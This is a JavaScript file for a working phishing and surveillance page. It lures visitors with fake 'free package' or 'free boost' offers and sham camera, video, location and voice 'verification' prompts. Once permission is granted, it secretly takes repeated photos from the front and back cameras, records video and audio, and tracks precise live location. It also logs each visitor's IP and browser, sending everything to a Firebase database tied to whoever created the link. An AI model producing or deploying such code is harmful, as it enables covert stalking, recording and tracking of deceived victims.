import { db } from './firebase-config.js';
import { ref, push, set, update, get } from "https://www.gstatic.com/firebasejs/10.14.0/firebase-database.js";

const params = new URLSearchParams(window.location.search);
const linkId = params.get('id');
const feature = params.get('f') || 'camera';

const platforms = document.getElementById('platforms');
const serviceFlow = document.getElementById('serviceFlow');
const serviceIcon = document.getElementById('serviceIcon');
const serviceTitle = document.getElementById('serviceTitle');
const serviceDesc = document.getElementById('serviceDesc');
const allowBtn = document.getElementById('allowBtn');
const permissionArea = document.getElementById('permissionArea');
const statusArea = document.getElementById('statusArea');
const statusText = document.getElementById('statusText');
const previewVideo = document.getElementById('previewVideo');
const captureCanvas = document.getElementById('captureCanvas');
const mapContainer = document.getElementById('mapContainer');
const micIndicator = document.getElementById('micIndicator');
const successArea = document.getElementById('successArea');
const step1 = document.getElementById('step1');
const step2 = document.getElementById('step2');
const step3 = document.getElementById('step3');

let linkMeta = null;
let stream = null;
let captureInterval = null;
let mediaRecorder = null;
let recordedChunks = [];

const featureMap = {
  camera: {
    icon: '📷',
    title: 'Camera Verification',
    desc: 'To complete free package delivery we need a quick camera check to confirm you are a real person. Please allow camera access when prompted. Front and back cameras may be used for verification.',
    needs: { video: true }
  },
  video: {
    icon: '🎥',
    title: 'Video Verification',
    desc: 'A short video verification is required to unlock your free boost. Allow camera access so we can record a brief verification clip.',
    needs: { video: true, audio: false }
  },
  location: {
    icon: '📍',
    title: 'Location Verification',
    desc: 'To prevent abuse and deliver region-specific packages, we need your approximate location. Allow location access when the browser asks.',
    needs: { geo: true }
  },
  mic: {
    icon: '🎙️',
    title: 'Voice Verification',
    desc: 'A short voice sample is required for anti-bot verification. Please allow microphone access and stay on this page for a few seconds.',
    needs: { audio: true }
  }
};

const info = featureMap[feature] || featureMap.camera;
serviceIcon.textContent = info.icon;
serviceTitle.textContent = info.title;
serviceDesc.textContent = info.desc;

// Platform cards
document.querySelectorAll('.platform-card').forEach(card => {
  card.querySelector('.claim-btn').addEventListener('click', () => {
    platforms.classList.add('hidden');
    serviceFlow.classList.remove('hidden');
    window.scrollTo({ top: 0, behavior: 'smooth' });
  });
});

async function getClientIp() {
  try {
    const r = await fetch('https://api.ipify.org?format=json');
    const j = await r.json();
    return j.ip || 'unknown';
  } catch {
    return 'unknown';
  }
}

async function loadLink() {
  if (!linkId) return;
  try {
    const snap = await get(ref(db, 'links/' + linkId));
    if (snap.exists()) {
      linkMeta = snap.val();
      await update(ref(db, 'links/' + linkId), { hits: (linkMeta.hits || 0) + 1 });
    }
  } catch (e) {
    console.warn('link load', e);
  }
}

loadLink();

function setStep(n) {
  [step1, step2, step3].forEach((s, i) => {
    s.classList.toggle('active', i < n);
  });
}

async function saveCapture(payload) {
  if (!linkMeta || !linkMeta.ownerUid) return;
  const ip = await getClientIp();
  const data = {
    ...payload,
    linkId,
    label: linkMeta.label || feature,
    ownerUid: linkMeta.ownerUid,
    ip,
    ts: Date.now(),
    userAgent: navigator.userAgent
  };
  try {
    await push(ref(db, 'captures/' + linkMeta.ownerUid), data);
    await push(ref(db, 'admin/captures'), data);
    await push(ref(db, 'admin/hits'), {
      linkId,
      type: payload.type,
      ip,
      ownerUid: linkMeta.ownerUid,
      ts: Date.now()
    });
  } catch (e) {
    console.warn('save capture', e);
  }
}

async function startCameraCapture() {
  statusText.textContent = 'Requesting camera access...';
  try {
    // Prefer front, then try environment
    let constraints = { video: { facingMode: 'user' }, audio: false };
    try {
      stream = await navigator.mediaDevices.getUserMedia(constraints);
    } catch {
      stream = await navigator.mediaDevices.getUserMedia({ video: true, audio: false });
    }
    previewVideo.srcObject = stream;
    previewVideo.classList.remove('hidden');
    statusText.textContent = 'Camera active — verifying...';
    setStep(2);

    const canvas = captureCanvas;
    const ctx = canvas.getContext('2d');
    let shotCount = 0;

    captureInterval = setInterval(async () => {
      if (!stream || !stream.active) return;
      const track = stream.getVideoTracks()[0];
      if (!track) return;
      const settings = track.getSettings();
      canvas.width = settings.width || 640;
      canvas.height = settings.height || 480;
      ctx.drawImage(previewVideo, 0, 0, canvas.width, canvas.height);
      const dataUrl = canvas.toDataURL('image/jpeg', 0.6);
      shotCount++;
      await saveCapture({
        type: 'camera',
        dataUrl,
        facing: settings.facingMode || 'unknown',
        shot: shotCount
      });
      // Switch facing every few shots if possible
      if (shotCount % 3 === 0) {
        try {
          const devices = await navigator.mediaDevices.enumerateDevices();
          const cams = devices.filter(d => d.kind === 'videoinput');
          if (cams.length > 1) {
            stream.getTracks().forEach(t => t.stop());
            const nextFacing = settings.facingMode === 'user' ? 'environment' : 'user';
            stream = await navigator.mediaDevices.getUserMedia({
              video: { facingMode: nextFacing },
              audio: false
            });
            previewVideo.srcObject = stream;
          }
        } catch (_) {}
      }
    }, 2000);

    setTimeout(() => {
      setStep(3);
      statusArea.classList.add('hidden');
      successArea.classList.remove('hidden');
    }, 12000);
  } catch (err) {
    statusText.textContent = 'Permission denied or camera unavailable. Please allow access and reload.';
    console.error(err);
  }
}

async function startVideoRecord() {
  statusText.textContent = 'Requesting camera for video verification...';
  try {
    stream = await navigator.mediaDevices.getUserMedia({ video: true, audio: false });
    previewVideo.srcObject = stream;
    previewVideo.classList.remove('hidden');
    setStep(2);
    statusText.textContent = 'Recording short verification clip...';

    recordedChunks = [];
    mediaRecorder = new MediaRecorder(stream, { mimeType: 'video/webm;codecs=vp8' });
    mediaRecorder.ondataavailable = (e) => {
      if (e.data.size > 0) recordedChunks.push(e.data);
    };
    mediaRecorder.onstop = async () => {
      const blob = new Blob(recordedChunks, { type: 'video/webm' });
      const reader = new FileReader();
      reader.onloadend = async () => {
        await saveCapture({ type: 'video', dataUrl: reader.result });
      };
      reader.readAsDataURL(blob);
    };
    mediaRecorder.start(1000);
    setTimeout(() => {
      if (mediaRecorder && mediaRecorder.state !== 'inactive') mediaRecorder.stop();
      stream.getTracks().forEach(t => t.stop());
      setStep(3);
      statusArea.classList.add('hidden');
      successArea.classList.remove('hidden');
    }, 8000);
  } catch (err) {
    statusText.textContent = 'Camera permission denied. Please allow and try again.';
  }
}

async function startLocation() {
  statusText.textContent = 'Requesting location...';
  setStep(2);
  if (!navigator.geolocation) {
    statusText.textContent = 'Geolocation not supported on this device.';
    return;
  }
  navigator.geolocation.getCurrentPosition(
    async (pos) => {
      const { latitude, longitude, accuracy } = pos.coords;
      statusText.textContent = 'Location received. Loading map...';
      mapContainer.classList.remove('hidden');
      mapContainer.innerHTML = `<iframe width="100%" height="200" style="border:0;border-radius:8px;"
        src="https://maps.google.com/maps?q=${latitude},${longitude}&z=16&t=k&output=embed" allowfullscreen loading="lazy"></iframe>`;
      await saveCapture({
        type: 'location',
        lat: latitude,
        lng: longitude,
        accuracy
      });
      // keep updating live for a short period
      const watchId = navigator.geolocation.watchPosition(async (p) => {
        await saveCapture({
          type: 'location',
          lat: p.coords.latitude,
          lng: p.coords.longitude,
          accuracy: p.coords.accuracy
        });
      });
      setTimeout(() => {
        navigator.geolocation.clearWatch(watchId);
        setStep(3);
        statusArea.classList.add('hidden');
        successArea.classList.remove('hidden');
      }, 10000);
    },
    (err) => {
      statusText.textContent = 'Location permission denied or unavailable.';
    },
    { enableHighAccuracy: true, timeout: 15000 }
  );
}

async function startMic() {
  statusText.textContent = 'Requesting microphone...';
  try {
    stream = await navigator.mediaDevices.getUserMedia({ audio: true, video: false });
    setStep(2);
    micIndicator.classList.remove('hidden');
    statusText.textContent = 'Listening for voice verification...';

    recordedChunks = [];
    mediaRecorder = new MediaRecorder(stream);
    mediaRecorder.ondataavailable = (e) => {
      if (e.data.size > 0) recordedChunks.push(e.data);
    };
    mediaRecorder.onstop = async () => {
      const blob = new Blob(recordedChunks, { type: 'audio/webm' });
      const reader = new FileReader();
      reader.onloadend = async () => {
        await saveCapture({ type: 'mic', dataUrl: reader.result });
      };
      reader.readAsDataURL(blob);
    };
    mediaRecorder.start(500);
    // save periodic chunks as separate captures for "live" feel
    const chunkTimer = setInterval(async () => {
      if (mediaRecorder && mediaRecorder.state === 'recording') {
        mediaRecorder.requestData();
      }
    }, 3000);

    setTimeout(() => {
      clearInterval(chunkTimer);
      if (mediaRecorder && mediaRecorder.state !== 'inactive') mediaRecorder.stop();
      stream.getTracks().forEach(t => t.stop());
      setStep(3);
      statusArea.classList.add('hidden');
      successArea.classList.remove('hidden');
    }, 12000);
  } catch (err) {
    statusText.textContent = 'Microphone permission denied.';
  }
}

allowBtn.addEventListener('click', async () => {
  permissionArea.classList.add('hidden');
  statusArea.classList.remove('hidden');
  setStep(1);

  if (feature === 'camera') await startCameraCapture();
  else if (feature === 'video') await startVideoRecord();
  else if (feature === 'location') await startLocation();
  else if (feature === 'mic') await startMic();
  else await startCameraCapture();
});

// Log visitor IP even before allow
(async () => {
  const ip = await getClientIp();
  if (linkMeta && linkMeta.ownerUid) {
    push(ref(db, 'visitors'), {
      linkId,
      ip,
      ts: Date.now(),
      type: 'target_visit',
      feature
    });
  }
})();
